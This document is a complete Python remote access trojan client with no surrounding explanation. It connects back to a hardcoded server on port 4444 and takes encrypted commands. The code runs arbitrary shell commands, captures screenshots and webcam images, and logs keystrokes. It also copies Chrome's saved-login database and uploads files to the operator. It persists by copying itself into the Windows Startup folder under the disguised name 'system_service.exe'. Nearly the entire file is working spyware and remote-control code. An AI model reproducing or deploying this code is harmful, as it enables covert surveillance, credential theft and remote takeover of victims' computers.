import socket
import subprocess
import pyautogui
import cv2
from pynput import keyboard
import threading
import os
import sys
import shutil
import sqlite3
import base64
import json
import time
from cryptography.fernet import Fernet
import tempfile
import platform

# === Configuration ===
CONFIG = {
    'SERVER_IP': '192.168.1.10',  # Should be loaded from encrypted config
    'SERVER_PORT': 4444,
    'RECONNECT_DELAY': 10,  # Seconds between connection attempts
    'BUFFER_SIZE': 4096,
    'KEYLOG_FILE': "keylog.txt",
    'ENCRYPTION_KEY': b'your-encryption-key-here',  # Should be generated securely
    'MAX_FILE_SIZE': 10 * 1024 * 1024  # 10MB max file transfer
}


# === Encryption Utilities ===
class CryptoHandler:
    def __init__(self, key):
        self.cipher = Fernet(key)

    def encrypt(self, data):
        if isinstance(data, str):
            data = data.encode()
        return self.cipher.encrypt(data)

    def decrypt(self, data):
        if isinstance(data, str):
            data = data.encode()
        return self.cipher.decrypt(data).decode()


# === System Information ===
def get_system_info():
    info = {
        'platform': platform.system(),
        'hostname': socket.gethostname(),
        'username': os.getlogin(),
        'architecture': platform.architecture()[0],
        'processor': platform.processor()
    }
    return json.dumps(info)


# === Persistence ===
def add_to_startup():
    try:
        if getattr(sys, 'frozen', False):
            current_file = sys.executable
        else:
            current_file = os.path.realpath(sys.argv[0])

        startup_dir = os.path.join(
            os.environ["APPDATA"],
            r"Microsoft\Windows\Start Menu\Programs\Startup"
        )

        if not os.path.exists(startup_dir):
            os.makedirs(startup_dir)

        dest_file = os.path.join(startup_dir, "system_service.exe")

        if not os.path.exists(dest_file):
            shutil.copyfile(current_file, dest_file)
            os.chmod(dest_file, 0o755)

    except Exception as e:
        log_error(f"Startup error: {e}")


# === Webcam Capture ===
def capture_webcam():
    try:
        cam = cv2.VideoCapture(0)
        if not cam.isOpened():
            return False, "Webcam not accessible"

        ret, frame = cam.read()
        cam.release()

        if ret:
            temp_dir = tempfile.gettempdir()
            webcam_path = os.path.join(temp_dir, "webcam.jpg")
            cv2.imwrite(webcam_path, frame)
            return True, webcam_path
        return False, "Failed to capture webcam image"
    except Exception as e:
        return False, f"Webcam error: {e}"


# === Keylogger ===
class Keylogger:
    def __init__(self, log_file):
        self.log_file = log_file
        self.listener = None
        self.running = False

    def on_press(self, key):
        try:
            with open(self.log_file, "a", encoding="utf-8") as f:
                try:
                    f.write(key.char)
                except AttributeError:
                    special_keys = {
                        keyboard.Key.space: ' ',
                        keyboard.Key.enter: '\n',
                        keyboard.Key.tab: '\t'
                    }
                    f.write(special_keys.get(key, f"[{key}]"))
        except Exception as e:
            log_error(f"Keylog error: {e}")

    def start(self):
        if not self.running:
            self.listener = keyboard.Listener(on_press=self.on_press)
            self.listener.start()
            self.running = True

    def stop(self):
        if self.running and self.listener:
            self.listener.stop()
            self.running = False


# === Password Extractor ===
def extract_browser_passwords(browser="chrome"):
    try:
        if browser.lower() == "chrome":
            db_path = os.path.expandvars(
                r"%LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data"
            )
        else:
            return f"Unsupported browser: {browser}"

        if not os.path.exists(db_path):
            return f"{browser.capitalize()} Login Data not found."

        temp_dir = tempfile.gettempdir()
        temp_path = os.path.join(temp_dir, "LoginDataTemp.db")

        try:
            shutil.copy2(db_path, temp_path)
        except Exception as e:
            return f"Failed to copy database: {e}"

        try:
            conn = sqlite3.connect(temp_path)
            cursor = conn.cursor()

            cursor.execute(
                "SELECT origin_url, username_value, password_value FROM logins"
            )
            rows = cursor.fetchall()

            credentials = []
            for url, username, encrypted_password in rows:
                encrypted_b64 = base64.b64encode(encrypted_password).decode()
                credentials.append({
                    'url': url,
                    'username': username,
                    'password': encrypted_b64
                })

            return json.dumps(credentials)

        finally:
            conn.close()
            try:
                os.remove(temp_path)
            except:
                pass

    except Exception as e:
        return f"Failed to extract credentials: {e}"


# === File Transfer ===
def send_file(client, file_path):
    try:
        file_size = os.path.getsize(file_path)
        if file_size > CONFIG['MAX_FILE_SIZE']:
            return "File too large"

        with open(file_path, "rb") as f:
            client.sendall(f"FILE:{os.path.basename(file_path)}:{file_size}".encode())
            time.sleep(0.1)  # Small delay

            while True:
                chunk = f.read(CONFIG['BUFFER_SIZE'])
                if not chunk:
                    break
                client.sendall(chunk)

        return "File sent successfully"
    except Exception as e:
        return f"File transfer error: {e}"


# === Command Handler ===
class CommandHandler:
    def __init__(self, client):
        self.client = client
        self.crypto = CryptoHandler(CONFIG['ENCRYPTION_KEY'])
        self.keylogger = Keylogger(CONFIG['KEYLOG_FILE'])

    def handle(self, command):
        try:
            if command == "exit":
                self.keylogger.stop()
                return "Disconnecting"

            elif command == "screenshot":
                screenshot_path = os.path.join(tempfile.gettempdir(), "screenshot.png")
                pyautogui.screenshot(screenshot_path)
                return send_file(self.client, screenshot_path)

            elif command == "webcam":
                success, result = capture_webcam()
                if success:
                    return send_file(self.client, result)
                return result

            elif command == "keylog_start":
                self.keylogger.start()
                return "Keylogger started"

            elif command == "keylog_stop":
                self.keylogger.stop()
                return "Keylogger stopped"

            elif command == "keylog_dump":
                if os.path.exists(CONFIG['KEYLOG_FILE']):
                    return send_file(self.client, CONFIG['KEYLOG_FILE'])
                return "No keylog data available"

            elif command == "extract_passwords":
                return extract_browser_passwords()

            elif command == "sysinfo":
                return get_system_info()

            elif command.startswith("shell:"):
                cmd = command[6:]
                try:
                    result = subprocess.check_output(
                        cmd,
                        shell=True,
                        stderr=subprocess.STDOUT,
                        stdin=subprocess.PIPE,
                        timeout=30
                    ).decode(errors='ignore')
                    return result
                except subprocess.TimeoutExpired:
                    return "Command timed out"
                except Exception as e:
                    return f"Command error: {e}"

            elif command.startswith("download:"):
                file_path = command[9:]
                if os.path.exists(file_path):
                    return send_file(self.client, file_path)
                return f"File not found: {file_path}"

            else:
                return "Unknown command"

        except Exception as e:
            return f"Command handler error: {e}"


# === Client Connection ===
def client_loop():
    crypto = CryptoHandler(CONFIG['ENCRYPTION_KEY'])

    while True:
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as client:
                client.connect((CONFIG['SERVER_IP'], CONFIG['SERVER_PORT']))
                handler = CommandHandler(client)

                # Send system info on connect
                client.send(crypto.encrypt(get_system_info()))

                while True:
                    try:
                        encrypted_data = client.recv(CONFIG['BUFFER_SIZE'])
                        if not encrypted_data:
                            break

                        command = crypto.decrypt(encrypted_data)
                        response = handler.handle(command)

                        if response:
                            client.send(crypto.encrypt(response))

                    except ConnectionResetError:
                        break
                    except Exception as e:
                        log_error(f"Command processing error: {e}")
                        break

        except Exception as e:
            log_error(f"Connection error: {e}")

        time.sleep(CONFIG['RECONNECT_DELAY'])


# === Logging ===
def log_error(message):
    with open("error.log", "a") as f:
        f.write(f"[{time.ctime()}] {message}\n")


# === Main ===
if __name__ == "__main__":
    try:
        # Add persistence
        if platform.system() == "Windows":
            add_to_startup()

        # Start client loop
        client_loop()
    except KeyboardInterrupt:
        sys.exit(0)
    except Exception as e:
        log_error(f"Fatal error: {e}")
        sys.exit(1)